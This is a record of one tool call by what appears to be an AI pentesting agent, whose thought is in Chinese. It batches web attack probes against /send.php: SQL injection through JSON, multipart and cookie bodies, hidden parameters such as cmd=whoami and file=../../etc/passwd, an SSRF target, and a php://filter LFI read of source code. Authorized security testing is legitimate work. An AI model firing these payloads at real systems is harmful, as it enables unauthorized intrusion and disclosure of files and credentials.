# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 执行尚未覆盖的扩展探测：不同Content-Type、隐藏参数、LFI、Cookie注入、虚拟主机

## Params

```json
{"@action":"tool_compose","human_readable_thought":"执行尚未覆盖的扩展探测：不同Content-Type、隐藏参数、LFI、Cookie注入、虚拟主机","identifier":"extended_attack_surface_probe","tool_compose_payload":"[{\"call_id\":\"json_content_type\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with Content-Type: application/json and JSON body containing SQL payload, observe if server parses differently than form-urlencoded\",\"depends_on\":[]},{\"call_id\":\"multipart_content_type\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with Content-Type: multipart/form-data with SQL payload in name field, check if PHP handles multipart differently\",\"depends_on\":[]},{\"call_id\":\"hidden_params_enum\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with hidden param names (action=file,cmd=whoami,file=../../etc/passwd,url=http://127.0.0.1,redirect=1,debug=1,test=1,flag=1) to probe for undisclosed functionality\",\"depends_on\":[]},{\"call_id\":\"php_filter_lfi\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /send.php?file=php://filter/read=convert.base64-encode/resource=send.php to test for LFI via php wrapper\",\"depends_on\":[]},{\"call_id\":\"cookie_injection\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /index.html with Cookie containing SQL payload to test cookie-based injection\",\"depends_on\":[]}]"}
```

